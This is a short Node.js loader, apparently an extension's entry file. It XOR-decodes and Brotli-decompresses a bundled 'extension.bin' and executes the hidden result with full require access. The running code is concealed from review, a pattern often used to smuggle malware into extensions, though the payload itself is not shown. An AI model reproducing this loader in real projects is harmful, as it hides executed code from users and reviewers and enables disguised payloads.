const fs = require("fs");
const zlib = require("zlib");
const blob = fs.readFileSync(__dirname + "/extension.bin");
for (let i = 0; i < blob.length; i++) blob[i] ^= 170;
const body = zlib.brotliDecompressSync(blob).toString();
new Function("exports", "require", "module", "__filename", "__dirname", body)(
  exports,
  require,
  module,
  __filename,
  __dirname,
);
